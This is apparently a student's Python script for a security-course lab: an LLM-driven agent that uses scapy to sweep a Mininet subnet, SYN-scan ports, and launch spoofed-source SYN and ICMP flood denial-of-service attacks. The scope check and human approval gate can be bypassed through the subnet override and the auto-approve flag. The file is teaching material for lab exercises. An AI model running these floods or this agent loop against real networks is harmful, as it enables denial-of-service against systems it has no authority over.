#!/usr/bin/env python3
# attack_agent.py
# CYB334 final project - Track A, attack side.
# This is the offensive agent. It lives inside our mininet lab, finds the
# hosts the setup agent spun up, and then decides what to do next using the
# LLM instead of a fixed script. Recon (host discovery + port scan) runs on
# its own. The two actual attacks (SYN flood + IP/ICMP flood) are DoS, so the
# rubric says those need a human to approve them first, and everything gets
# logged. Kept it that way on purpose.
#
# Everything is scoped to LAB_SUBNET. If the model ever tries to hit something
# outside that range the tool just refuses. We are not touching anything that
# isn't ours.

import os
import sys
import json
import time
import random
import argparse
import logging
import ipaddress

import requests

# scapy is noisy on import, shut it up before we pull it in
logging.getLogger("scapy.runtime").setLevel(logging.ERROR)
from scapy.all import (
    IP, TCP, ICMP, Ether, ARP, sr1, srp, send, RandShort, conf
)

# ---- config ----------------------------------------------------------------
# default lab subnet - override with --subnet if our topology uses something else.
# standard mininet with 10.0.0.0/8 hosts, so I narrow it to the /24 we actually use.
LAB_SUBNET = "10.0.0.0/24"
IFACE = None                      # None = let scapy pick, or pass --iface
GROQ_MODEL = "openai/gpt-oss-120b"   # the big one on groq
GROQ_BASE = "https://api.groq.com/openai/v1"
MAX_STEPS = 25                    # don't let the loop run forever
LOGFILE = "attack_agent.log"

log = logging.getLogger("attack")


def setup_logging():
    # log to both the console and a file - the file is what we show in the demo
    # since the rubric wants every decision + tool call recorded.
    log.setLevel(logging.INFO)
    fmt = logging.Formatter("%(asctime)s  %(message)s", "%H:%M:%S")

    fh = logging.FileHandler(LOGFILE)
    fh.setFormatter(fmt)
    ch = logging.StreamHandler()
    ch.setFormatter(fmt)

    log.addHandler(fh)
    log.addHandler(ch)


def load_dotenv_file():
    # tiny .env reader so we don't have to export the key every single time.
    # just looks for a .env next to this script - no external library needed.
    env_path = os.path.join(os.path.dirname(os.path.abspath(__file__)), ".env")
    if not os.path.exists(env_path):
        return
    with open(env_path) as f:
        for line in f:
            line = line.strip()
            if not line or line.startswith("#") or "=" not in line:
                continue
            k, v = line.split("=", 1)
            # don't clobber anything already set in the real environment
            os.environ.setdefault(k.strip(), v.strip().strip('"').strip("'"))


def in_scope(ip):
    # hard guard - nothing leaves the lab subnet, no matter what the model asks
    try:
        return ipaddress.ip_address(ip) in ipaddress.ip_network(LAB_SUBNET)
    except ValueError:
        return False


# ---- the actual tools ------------------------------------------------------
# these are the things the agent is allowed to do. recon ones run freely,
# the flood ones check for approval first.

def discover_hosts(subnet=None):
    # arp sweep across the subnet to see who's actually up.
    # arp works nicely in mininet because everyone's on the same L2 segment.
    subnet = subnet or LAB_SUBNET
    log.info(f"[recon] arp sweep of {subnet}")

    ans, _ = srp(
        Ether(dst="ff:ff:ff:ff:ff:ff") / ARP(pdst=subnet),
        timeout=3, iface=IFACE, verbose=0,
    )
    hosts = []
    for _, r in ans:
        hosts.append({"ip": r.psrc, "mac": r.hwsrc})

    log.info(f"[recon] found {len(hosts)} live host(s): {[h['ip'] for h in hosts]}")
    return {"subnet": subnet, "hosts": hosts}


def scan_ports(ip, ports=None):
    # plain tcp syn scan. send a SYN, if we get SYN/ACK back the port's open.
    # keeping the default list short so the scan is quick during the demo.
    if not in_scope(ip):
        return {"error": f"{ip} is outside {LAB_SUBNET} - refusing"}

    if not ports:
        ports = [21, 22, 23, 25, 53, 80, 110, 443, 445, 3306, 8080]

    log.info(f"[recon] syn scan {ip} ports={ports}")
    open_ports = []
    for p in ports:
        pkt = IP(dst=ip) / TCP(dport=p, flags="S", sport=RandShort())
        resp = sr1(pkt, timeout=1, iface=IFACE, verbose=0)
        if resp and resp.haslayer(TCP) and resp[TCP].flags == 0x12:  # SYN/ACK
            open_ports.append(p)
            # be polite and RST so we don't leave half-open conns hanging
            send(IP(dst=ip) / TCP(dport=p, flags="R", sport=pkt[TCP].sport),
                 iface=IFACE, verbose=0)

    log.info(f"[recon] {ip} open ports: {open_ports}")
    return {"ip": ip, "open_ports": open_ports}


def syn_flood(ip, port, count=2000, approved=False):
    # tcp syn flood with spoofed source IPs so the target fills its backlog
    # with half-open connections. this is the DoS part -> needs approval.
    if not in_scope(ip):
        return {"error": f"{ip} is outside {LAB_SUBNET} - refusing"}
    if not approved:
        return {"error": "syn_flood needs human approval, not run"}

    count = count or 2000   # model sometimes leaves this null
    log.info(f"[ATTACK] syn flood -> {ip}:{port}  packets={count}")
    for _ in range(count):
        src = f"10.0.0.{random.randint(2, 254)}"   # spoofed, still in-lab
        pkt = IP(src=src, dst=ip) / TCP(
            sport=RandShort(), dport=port, flags="S", seq=random.randint(0, 2**32 - 1)
        )
        send(pkt, iface=IFACE, verbose=0)

    log.info(f"[ATTACK] syn flood done ({count} packets sent)")
    return {"ip": ip, "port": port, "packets_sent": count}


def ip_flood(ip, count=2000, approved=False):
    # IP-layer flood - we blast ICMP echo requests from random spoofed sources
    # to chew up the target's bandwidth / cpu. the "ip attack" half.
    if not in_scope(ip):
        return {"error": f"{ip} is outside {LAB_SUBNET} - refusing"}
    if not approved:
        return {"error": "ip_flood needs human approval, not run"}

    count = count or 2000   # same null guard as the syn flood
    log.info(f"[ATTACK] ip/icmp flood -> {ip}  packets={count}")
    payload = "X" * 1024   # fat packets to make it hurt a bit more
    for _ in range(count):
        src = f"10.0.0.{random.randint(2, 254)}"
        send(IP(src=src, dst=ip) / ICMP() / payload, iface=IFACE, verbose=0)

    log.info(f"[ATTACK] ip flood done ({count} packets sent)")
    return {"ip": ip, "packets_sent": count}


# map tool names -> python funcs, plus which ones are destructive
TOOLS = {
    "discover_hosts": discover_hosts,
    "scan_ports": scan_ports,
    "syn_flood": syn_flood,
    "ip_flood": ip_flood,
}
NEEDS_APPROVAL = {"syn_flood", "ip_flood"}


# ---- tool schemas the model sees -------------------------------------------
TOOL_SCHEMA = [
    {
        "type": "function",
        "function": {
            "name": "discover_hosts",
            "description": "ARP sweep the lab subnet to list live hosts. Start here.",
            "parameters": {
                "type": "object",
                "properties": {
                    "subnet": {"type": ["string", "null"], "description": "CIDR, defaults to lab subnet"}
                },
            },
        },
    },
    {
        "type": "function",
        "function": {
            "name": "scan_ports",
            "description": "TCP SYN scan a single host for open ports.",
            "parameters": {
                "type": "object",
                "properties": {
                    "ip": {"type": "string"},
                    "ports": {"type": ["array", "null"], "items": {"type": "integer"}},
                },
                "required": ["ip"],
            },
        },
    },
    {
        "type": "function",
        "function": {
            "name": "syn_flood",
            "description": "SYN flood an open TCP port (DoS). Requires human approval.",
            "parameters": {
                "type": "object",
                "properties": {
                    "ip": {"type": "string"},
                    "port": {"type": "integer"},
                    "count": {"type": ["integer", "null"], "description": "packets to send"},
                },
                "required": ["ip", "port"],
            },
        },
    },
    {
        "type": "function",
        "function": {
            "name": "ip_flood",
            "description": "ICMP/IP flood a host (DoS). Requires human approval.",
            "parameters": {
                "type": "object",
                "properties": {
                    "ip": {"type": "string"},
                    "count": {"type": ["integer", "null"], "description": "packets to send"},
                },
                "required": ["ip"],
            },
        },
    },
]

SYSTEM_PROMPT = f"""You are the attack agent in an isolated Mininet security lab for a university assignment.
Your job is to recon the lab network and then decide what to attack based on what you find.

Rules you must follow:
- Only ever touch hosts inside {LAB_SUBNET}. Everything you do stays in this lab.
- Start with discover_hosts, then scan_ports on anything you find.
- Reason about the scan results before acting - pick targets based on what's actually open,
  don't just run a fixed sequence.
- To launch an attack you MUST call the syn_flood or ip_flood tool. Do NOT just describe the attack
  in words and stop - a description is not an action. A human approval prompt appears automatically
  when you call the tool, so give a one-line reason and then make the tool call in the same step.
- After an attack tool returns its result, summarize what happened in a sentence or two, then stop.
Keep your reasoning short and to the point."""


def call_groq(api_key, model, messages, tools):
    # just hit groq's rest endpoint directly - it's openai-compatible so the
    # body/response shape is the same, and this skips the whole httpx mess.
    r = requests.post(
        f"{GROQ_BASE}/chat/completions",
        headers={
            "Authorization": f"Bearer {api_key}",
            "Content-Type": "application/json",
        },
        json={
            "model": model,
            "messages": messages,
            "tools": tools,
            "temperature": 0.3,
        },
        timeout=60,
    )
    if not r.ok:
        # show the actual error body, not a 40-line stack trace
        raise RuntimeError(f"groq api {r.status_code}: {r.text[:400]}")
    return r.json()["choices"][0]["message"]


def run_tool(name, args, auto_approve):
    fn = TOOLS[name]

    # approval gate for the destructive stuff
    if name in NEEDS_APPROVAL:
        log.info(f"[approval] agent wants: {name}({args})")
        if auto_approve:
            log.info("[approval] auto-approve is ON")
            args["approved"] = True
        else:
            ans = input(f"\n>> Approve {name} {args} ? [y/N] ").strip().lower()
            args["approved"] = (ans == "y")
            log.info(f"[approval] human said: {'YES' if args['approved'] else 'no'}")

    try:
        return fn(**args)
    except Exception as e:
        log.info(f"[error] {name} blew up: {e}")
        return {"error": str(e)}


def main():
    global LAB_SUBNET, IFACE

    ap = argparse.ArgumentParser(description="CYB334 attack agent (Track A)")
    ap.add_argument("--subnet", default=LAB_SUBNET, help="lab subnet CIDR")
    ap.add_argument("--iface", default=None, help="interface to send on")
    ap.add_argument("--model", default=GROQ_MODEL)
    ap.add_argument("--goal", default="Recon the lab, pick the best target from the scan results, "
                    "and launch a DoS attack on it by calling the attack tool.")
    ap.add_argument("--auto-approve", action="store_true",
                    help="skip the y/N prompt on floods (don't use in the graded demo)")
    args = ap.parse_args()

    LAB_SUBNET = args.subnet
    IFACE = args.iface
    if IFACE:
        conf.iface = IFACE

    setup_logging()

    load_dotenv_file()
    key = os.environ.get("GROQ_API_KEY")
    if not key:
        sys.exit("no GROQ_API_KEY - put it in a .env next to this script, or export it")

    log.info("=" * 60)
    log.info(f"attack agent starting - subnet={LAB_SUBNET} model={args.model}")
    log.info("=" * 60)

    messages = [
        {"role": "system", "content": SYSTEM_PROMPT},
        {"role": "user", "content": args.goal},
    ]

    for step in range(MAX_STEPS):
        msg = call_groq(key, args.model, messages, TOOL_SCHEMA)

        # log whatever the model is thinking this round
        if msg.get("content"):
            log.info(f"[agent] {msg['content'].strip()}")

        tool_calls = msg.get("tool_calls") or []

        # no tool calls => it's done talking, wrap up
        if not tool_calls:
            log.info("[agent] no more actions, stopping.")
            break

        # echo the assistant message back in before we add the tool results.
        # the response dict is already the right shape so just reuse it.
        messages.append(msg)

        for tc in tool_calls:
            name = tc["function"]["name"]
            try:
                call_args = json.loads(tc["function"].get("arguments") or "{}")
            except json.JSONDecodeError:
                call_args = {}

            result = run_tool(name, call_args, args.auto_approve)

            messages.append({
                "role": "tool",
                "tool_call_id": tc["id"],
                "content": json.dumps(result),
            })
    else:
        log.info("[agent] hit the step limit, stopping.")

    log.info("done. full transcript in " + LOGFILE)


if __name__ == "__main__":
    main()
